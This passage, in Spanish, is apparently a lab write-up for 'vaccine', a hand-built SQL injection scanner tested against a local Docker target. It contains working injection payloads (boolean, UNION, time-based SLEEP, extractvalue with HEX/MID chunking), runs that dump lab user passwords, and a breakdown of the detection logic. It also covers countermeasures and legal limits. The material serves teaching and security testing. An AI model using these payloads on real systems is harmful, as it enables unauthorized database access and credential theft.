    [+] boolean-based blind: password=x' OR '1'='1'-- -
    [+] UNION-based: password=x' UNION SELECT 'qZx0qZx','qZx1qZx'-- -  (2 columns, reflected at position 2)
    [+] engine: SQLite
    [+] version: 3.40.1
    [+] database: main
...
[!] VULNERABLE  (results saved to vaccine_results.json)
$ docker exec vaccine_scanner vaccine "http://web:8000/sqlite/product?foo=1"; echo "exit=$?"
vaccine 1.0: testing GET http://web:8000/sqlite/product
  parameters: foo

[*] testing parameter: 'foo'
    not injectable

[-] no injection found  (results saved to vaccine_results.json)
exit=2
```

Ahora sí sale la booleana por `password`, con UNION de 2 columnas (se pinta la
2ª). Encaja con la sección 5: por `username` no hay ninguna de las dos, porque
la primera fila es siempre la del admin real (y con `-- -` la contraseña deja
de importar: verdadera y falsa entran igual). Un parámetro que no llega al SQL
da la misma página con las dos condiciones y se descarta en la primera regla:
`foo` sale "not injectable". La prueba automática añade el caso de un campo
`remember=1` enviado al login.

### 7.4 El login de MySQL por `username`: `products\nusers`

Problema: por `username` en el login de MySQL no hay UNION (la primera fila es
la del admin real, sección 5), así que todo tiene que salir por `extractvalue`,
el plan B de la sección 4. La primera versión mandaba la subconsulta entera en
una sola petición y leía lo que hubiera en el error:

```
$ docker exec vaccine_scanner /tmp/vaccine_old -X POST --data "username=admin&password=x" -o /tmp/ml.json "http://web:8000/mysql/login" | head -n 11
vaccine 1.0: testing POST http://web:8000/mysql/login
  parameters: username, password

[*] testing parameter: 'username'
    [+] error-based: username=admin'
    [+] time-based blind: username=admin' AND SLEEP(5)-- -
    [+] engine: MySQL
    [+] version: 8.0.46
    [+] database: shop
    [+] tables: products\nusers
    [+] products\nusers (): 0 row(s)
```

Son los dos problemas de la sección 4 a la vez: el salto de línea entre tablas
llegó como el texto `\n`, así que salió **una** tabla falsa `products\nusers`
sin columnas ni filas; y aunque el separador hubiera llegado bien, cualquier
volcado de más de 32 caracteres se habría cortado.

Decisión, la misma que a mano: pedir el valor en **hexadecimal** (`HEX()`,
nada que la web pueda escapar) y **a trozos** (`MID()`), 24 dígitos cada vez,
hasta que llega un trozo más corto. Al final, `bytes.fromhex(...)`. El salto de
línea viaja como `0A` y vuelve a ser un salto de línea de verdad. Un detalle
que no estaba a mano: en la herramienta el valor va envuelto en los centinelas
`VxV`, así que la pieza que lee la web ocupa `~` + `VxV` + 24 dígitos + `VxV`
= **31 caracteres**, por debajo del límite de 32 (a mano, sin centinelas, eran
`~` + 24 = 25). Una petición real de la versión de MySQL:

```
-> username = admin' AND extractvalue(1,concat(0x7e,(SELECT CONCAT(0x567856,MID(HEX((SELECT @@version)),1,24),0x567856))))-- -
<- ['<pre>(1105, &quot;XPATH syntax error: &#x27;~VxV382E302E3436VxV&#x27;&quot;)</pre>']
8.0.46
```

(`382E302E3436` es `8.0.46` en hexadecimal; el trozo trae menos de 24 dígitos
y por tanto es el último.) Cómo lo verificamos: el mismo escaneo, ahora con la
versión actual.

```
$ docker exec vaccine_scanner vaccine -X POST --data "username=admin&password=x" -o /tmp/ml.json "http://web:8000/mysql/login" | head -n 17
vaccine 1.0: testing POST http://web:8000/mysql/login
  parameters: username, password

[*] testing parameter: 'username'
    [+] error-based: username=admin'
    [+] time-based blind: username=admin' AND SLEEP(5)-- -
    [+] engine: MySQL
    [+] version: 8.0.46
    [+] database: shop
    [+] tables: products, users
    [+] products (description, id, name, price): 3 row(s)
          Fast and light | 1 | Laptop | 999.00
          Mechanical, clicky | 2 | Keyboard | 49.90
          27 inch, 4K | 3 | Monitor | 199.00
    [+] users (email, id, password, username): 3 row(s)
          admin@shop.local | 1 | S3cr3t_P4ss! | admin
          alice@shop.local | 2 | alicepw | alice
```

(Sigue la fila de `bob`, cortada por el `head`, y el parámetro `password`, que
va por UNION.) Mismas tablas y el mismo volcado que por UNION, con muchas más
peticiones.

### 7.5 Un script lee el código de salida: `-X PUT`

Problema: un script que use `vaccine` mirará el código de salida. Definimos:
`0` si encuentra inyección, `2` si no, `1` si la entrada es inválida. Con
`?foo=1` ya vimos `exit=2` ("no injection found"). Probamos entradas
inválidas, con la versión anterior:

```
$ docker exec vaccine_scanner /tmp/vaccine_old -X PUT "http://web:8000/sqlite/product?id=1"; echo "exit=$?"
usage: vaccine [-h] [-o FILE] [-X METHOD] [--data K=V&...] [--cookie C]
               [--user-agent UA] [-V]
               url
vaccine: error: method must be GET or POST
exit=2
```

Trampa: los errores de opciones los detecta `argparse`, que por defecto sale
con **2**, el mismo código que "no hay inyección". Un script habría leído
"`-X PUT`: no vulnerable". Lo mismo con una opción inexistente (`--bogus`):
`exit=2`. Decisión: el *parser* sobrescribe `error()` para salir con `1`, como
el resto de errores de entrada. Con la versión actual:

```
$ docker exec vaccine_scanner vaccine -X PUT "http://web:8000/sqlite/product?id=1"; echo "exit=$?"
usage: vaccine [-h] [-o FILE] [-X METHOD] [--data K=V&...] [--cookie C]
               [--user-agent UA] [-V]
               url
vaccine: error: method must be GET or POST
exit=1
$ docker exec vaccine_scanner vaccine --bogus x; echo "exit=$?"
usage: vaccine [-h] [-o FILE] [-X METHOD] [--data K=V&...] [--cookie C]
               [--user-agent UA] [-V]
               url
vaccine: error: unrecognized arguments: --bogus
exit=1
$ docker exec vaccine_scanner vaccine http://web:8000/; echo "exit=$?"
vaccine: the URL has no parameters to test (e.g. http://host/page?id=1)
exit=1
$ docker exec vaccine_scanner vaccine -X POST http://web:8000/sqlite/login; echo "exit=$?"
vaccine: POST needs --data "k=v&..."
exit=1
$ docker exec vaccine_scanner vaccine ftp://x; echo "exit=$?"
vaccine: not an http(s) URL: 'ftp://x'
exit=1
```

Cómo lo verificamos: la prueba automática comprueba que `-X PUT` y una opción
inexistente salen con 1, no con 2.

### 7.6 El fichero de resultados: el JSON guardaba la descripción

Problema: el enunciado pide guardar los datos en un fichero. Cada ejecución se
**añade** a un JSON (`-o FILE`, o `vaccine_results.json` en el directorio
actual, que se crea la primera vez). Se escribe a un `.tmp` y se renombra
(`os.replace`) para no dejar nunca un fichero a medias. Con la versión anterior:

```
$ docker exec vaccine_scanner /tmp/vaccine_old -o /tmp/o1.json "http://web:8000/sqlite/product?id=1" > /dev/null
$ docker exec vaccine_scanner sed -n 18,28p /tmp/o1.json
            "type": "boolean-based blind",
            "payload": "id=1 AND 1=1-- -"
          },
          {
            "type": "UNION-based",
            "payload": "4 columns, reflected at position 1"
          }
        ],
        "data": {
          "version": "3.40.1",
          "database": "main",
```

Mal: el `"payload"` de UNION es la **descripción** (`"4 columns, reflected at
position 1"`) y el enunciado pide el *payload* usado. Decisión: `"payload"` es
la cadena que se mandó de verdad, como en las otras técnicas, y la descripción
va aparte en `"detail"`. Con la versión actual, el principio del fichero:

```
$ docker exec vaccine_scanner vaccine -o /tmp/demo.json "http://web:8000/sqlite/product?id=1" > /dev/null
$ docker exec vaccine_scanner head -n 28 /tmp/demo.json
[
  {
    "timestamp": "2026-12-13 19:35:48",
    "url": "http://web:8000/sqlite/product?id=1",
    "method": "GET",
    "results": [
      {
        "parameter": "id",
        "vulnerable": true,
        "engine": "SQLite",
        "context": "numeric",
        "techniques": [
          {
            "type": "error-based",
            "payload": "id=1'"
          },
          {
            "type": "boolean-based blind",
            "payload": "id=1 AND 1=1-- -"
          },
          {
            "type": "UNION-based",
            "payload": "id=-1 UNION SELECT 'qZx0qZx','qZx1qZx','qZx2qZx','qZx3qZx'-- -",
            "detail": "4 columns, reflected at position 1"
          }
        ],
        "data": {
          "version": "3.40.1",
```

Detrás vienen los datos extraídos (`"data"`: versión, base, tablas con sus
columnas y filas). La prueba automática comprueba que el fichero guarda el
*payload* real de UNION.

### 7.7 Bonus: cabeceras

`--user-agent` y `--cookie` cambian las cabeceras de todas las peticiones:

```
$ docker exec vaccine_scanner vaccine --cookie "session=abc" --user-agent "Mozilla/5.0" -o /tmp/ua.json "http://web:8000/sqlite/product?id=1" | tail -n 1
[!] VULNERABLE  (results saved to /tmp/ua.json)
```

---

## Epílogo

### El programa por partes

[`vaccine`](../vaccine) repite los pasos anteriores sobre **cada parámetro**.
Con lo que se ha ido viendo, el recorrido por parámetro es: error-based,
booleana, UNION y temporal; si hay motor reconocido, `exploit` pide versión,
base, tablas, columnas de cada tabla y el volcado.

- **Error-based.** Se añade al valor, en orden, `'`, `"`, `')`, `';`, `"))` y
  `` ` ``. La primera respuesta con una firma conocida marca el parámetro y el
  motor. Firmas: MySQL (*"SQL syntax ... MySQL"*, *"check the manual..."*),
  SQLite (`sqlite3.OperationalError`, *"unrecognized token"*, *"near
  "...": syntax error"*), PostgreSQL (`PSQLException`, *"unterminated quoted
  string"*), MS SQL Server (*"Unclosed quotation mark"*, `SqlClient`) y Oracle
  (`ORA-xxxxx`). Las cinco permiten **reconocer** cinco motores, pero solo
  MySQL y SQLite tienen dialecto para extraer datos; y en este laboratorio solo
  esos dos se pueden probar.
- **Boolean-based blind.** Cuatro parejas verdadera/falsa en total
  (`AND`/`OR` por contexto numérico/cadena): `AND 1=1`/`AND 1=2`,
  `OR 1=1`/`OR 1=2`, `' AND '1'='1`/`' AND '1'='2` y
  `' OR '1'='1'-- -`/`' OR '1'='2'-- -`. Se acepta si las dos páginas
  normalizadas no son iguales, ninguna es un error, una se parece más del 95 %
  a la original y la repetición da las mismas dos páginas.
- **UNION-based.** `ORDER BY` hasta el primer fallo (tope 15, si se alcanza se
  descarta), luego `UNION SELECT` con marcadores `qZx0qZx`, `qZx1qZx`, ... y se
  busca cuál aparece. Una respuesta con firma de error no cuenta como reflejo.
- **Time-based blind.** `valor AND SLEEP(5)-- -` y `valor' AND SLEEP(5)-- -`;
  tarda 4 s o más y la original no: es inyectable y el motor es MySQL. Solo se
  prueba con MySQL.
- **Extraer: `extract(expr)`.** Por UNION si hay columna reflejada (con
  centinelas `VxV`) y, si no y es MySQL, por `extractvalue` con `HEX()`/`MID()`
  a trozos de 24 dígitos.
- **Fichero de resultados.** JSON con histórico, escritura atómica; el
  `"payload"` es la cadena real y `"detail"` la descripción.

### Resumen: requisitos y cómo se cumplen

| Requisito | Cómo |
|---|---|
| `vaccine [-oX] URL` | `argparse`: `-o` fichero de datos, `-X` método. |
| GET y POST | GET usa los parámetros de la query; POST, los de `--data`. |
| Fichero de almacenamiento, creado en la 1ª ejecución | `-o` o `vaccine_results.json`; cada ejecución se **añade** (JSON). |
| ≥ 2 técnicas | Cuatro: error, booleana a ciegas, UNION y temporal a ciegas (esta, solo MySQL). |
| ≥ 2 motores | MySQL y SQLite: detección y extracción. PostgreSQL, SQL Server y Oracle: solo se reconocen por el error (sin probar aquí). |
| Si es vulnerable: parámetros, payload, bases, tablas, columnas, dump | Se imprime y se guarda en el fichero (el *payload* real de cada técnica; el volcado completo también por `extractvalue`, a trozos en hexadecimal). |
| Sin librerías que automaticen inyección | Solo biblioteca estándar; los payloads se construyen a mano. `PyMySQL` lo usa el **objetivo**, no la herramienta. |
| README y pruebas | `README.md` y `make test`. |

### Cómo se comprueba (`make test`)

`tools/test.sh` se ejecuta en el host y lanza el scanner contra el objetivo.
Cada comprobación imprime `PASS`/`FAIL`:

- Opciones y errores: `-V`, URL no http, URL sin parámetros, POST sin `--data`,
  y `-X PUT` / una opción inexistente salen con **1** (no con el 2 de
  `argparse`).
- SQLite (GET): sale de 0, motor SQLite, error + booleana + UNION, encuentra la
  tabla `users` y **saca la contraseña de `admin`**; el fichero de resultados
  se crea, es JSON válido, marca `"vulnerable": true` y guarda el *payload*
  real de UNION (`id=-1 UNION SELECT ... qZx0qZx ...`).
- MySQL (GET): motor MySQL, **temporal** a ciegas, y la contraseña del admin.
- POST (login SQLite): la **booleana** detecta `password`; un campo que el
  login ignora (`remember=1`) no se marca (salida 2).
- Login MySQL solo por `username` (sin UNION, todo por `extractvalue`): tablas
  bien separadas (`products, users`), columnas de `users`, la contraseña del
  admin y la última fila (`bob@shop.local`), muy por detrás del carácter 32.
- Parámetro no inyectable (`?foo=1`): "no injection found" y salida 2.
- Bonus: `--user-agent` sigue funcionando; el fichero por defecto se crea; el
  fichero guarda **histórico** (dos ejecuciones → dos entradas).

Cada arreglo de la sección 7 tiene su prueba, y cada una se ha visto fallar:
con el `vaccine` anterior (el de `2d36454`) copiado sobre
`/usr/local/bin/vaccine` del contenedor, el mismo `tools/test.sh` falla justo
en las comprobaciones de los arreglos. Con el contenedor limpio de ficheros
`/tmp/*.json` (si no, el JSON de una ejecución anterior puede enmascarar un
fallo):

```
$ make test 2>&1 | grep -E '^(  FAIL|[0-9]+ passed)'
  FAIL  -X PUT is refused with exit 1
  FAIL  an unknown option exits 1, not 2
  FAIL  storage keeps the real UNION payload
  FAIL  boolean-based detects the login
  FAIL  tables split correctly
  FAIL  users columns listed
  FAIL  admin password dumped
  FAIL  last row read (dump past 32 chars)
29 passed, 8 failed.
```

Con el actual (se filtran las líneas de las comprobaciones; el resto es la
salida de cada escaneo):

```
$ make test 2>&1 | grep -E '^(==|  PASS|  FAIL|[0-9]+ passed)'
== setup
  PASS  scanner reaches the web target
== options and errors
  PASS  -V shows the version
  PASS  a non-http URL is refused
  PASS  a URL without parameters is refused
  PASS  POST without --data is refused
  PASS  -X PUT is refused with exit 1
  PASS  an unknown option exits 1, not 2
== SQLite target (GET, numeric)
  PASS  injection reported (exit 0)
  PASS  engine detected as SQLite
  PASS  error-based detected
  PASS  boolean-based detected
  PASS  UNION-based detected
  PASS  tables found (users)
  PASS  admin password dumped
  PASS  storage file created
  PASS  storage file is valid JSON
  PASS  storage marks it vulnerable
  PASS  storage keeps the real UNION payload
== MySQL target (GET, numeric, time-based)
  PASS  injection reported (exit 0)
  PASS  engine detected as MySQL
  PASS  time-based blind detected
  PASS  admin password dumped
== POST login (SQLite, string context)
  PASS  POST injection reported (exit 0)
  PASS  a POST parameter is flagged
  PASS  boolean-based detects the login
  PASS  an ignored POST field is not flagged (exit 2)
== MySQL login via username (no UNION: error-based extraction)
  PASS  injection reported (exit 0)
  PASS  no UNION on username
  PASS  tables split correctly
  PASS  users columns listed
  PASS  admin password dumped
  PASS  last row read (dump past 32 chars)
== a non-injectable parameter
  PASS  no injection found (exit 2)
  PASS  reported as not vulnerable
== bonus
  PASS  custom --user-agent still works
  PASS  default storage file is created
  PASS  storage keeps a history (2 runs)
37 passed, 0 failed.
```

### Preguntas clave

| Pregunta | Respuesta corta |
|---|---|
| ¿Qué es una inyección SQL? | Meter SQL propio en una consulta porque la entrada se concatena sin tratarla como dato. |
| ¿Cómo la evitas? | Consultas parametrizadas (prepared statements) y no enseñar errores. |
| ¿Qué es lo primero que pruebas? | Una comilla: si rompe la página, la entrada llega al SQL; el error dice el motor. |
| ¿Cómo sabes si es número o cadena? | `1 OR 1=1` sin comillas funciona en numérico; en cadena hay que cerrar la comilla (`' OR '1'='1`). |
| ¿Diferencia entre booleana y temporal? | La booleana mira si la página cambia; la temporal, si tarda. Las dos son "a ciegas" (sin ver datos). |
| ¿Qué es UNION-based? | Añadir un `UNION SELECT` para que la consulta devuelva datos tuyos en las columnas que se pintan. |
| ¿Para qué el `ORDER BY`? | Para contar las columnas: el `UNION` necesita el mismo número. |
| ¿Por qué `-1` en el UNION? | Para que la fila original no exista y la primera (o única) fila sea la tuya. |
| ¿Por qué `GROUP_CONCAT`? | Para traer muchas filas/columnas en una sola celda reflejada. |
| ¿Por qué `table_schema=database()`? | En MySQL hay otras tablas con el mismo nombre (`performance_schema.users`). |
| ¿Por qué nombres en hex? | En MySQL `0x...` es una cadena sin comillas: el payload no depende de que se acepten. |
| ¿Y si no hay error ni cambio visible? | Queda la temporal (`SLEEP`): a ciegas del todo. |
| ¿Por qué no un umbral de parecido en la booleana? | En el login las dos páginas se parecen un 97,2 %: se compara igualdad y se repite la petición. |
| ¿Usaste sqlmap? | No: lo prohíbe el enunciado. Todo a mano con `urllib`. |

### Para qué sirve en el mundo real

**Caso de uso.** La **inyección SQL** es una de las vulnerabilidades web más
críticas (OWASP Top 10). Esta herramienta detecta y explota el fallo desde una
URL: es, a pequeña escala, lo que hacen `sqlmap` y los auditores web (*DAST*).

**Quién la usa.** *Pentesters* web, cazadores de *bug bounty*, equipos de
AppSec y desarrolladores que quieren entender el fallo para prevenirlo.

**Dónde SÍ y dónde NO.** Sí: aplicaciones propias o con permiso explícito (*bug
bounty* dentro de alcance, *pentest* contratado). No: webs ajenas sin permiso —
es un delito.

**Contramedida.** Consultas parametrizadas / *prepared statements*, un ORM,
validación de entrada, principio de **mínimo privilegio** en la cuenta de base
de datos y un WAF como capa extra.

**Por qué importa aprenderlo.** Entender el ataque es la forma más rápida de
aprender a escribir código que no lo sufra (parametrizar en vez de concatenar):
es, literalmente, el porqué del nombre *Vaccine*.
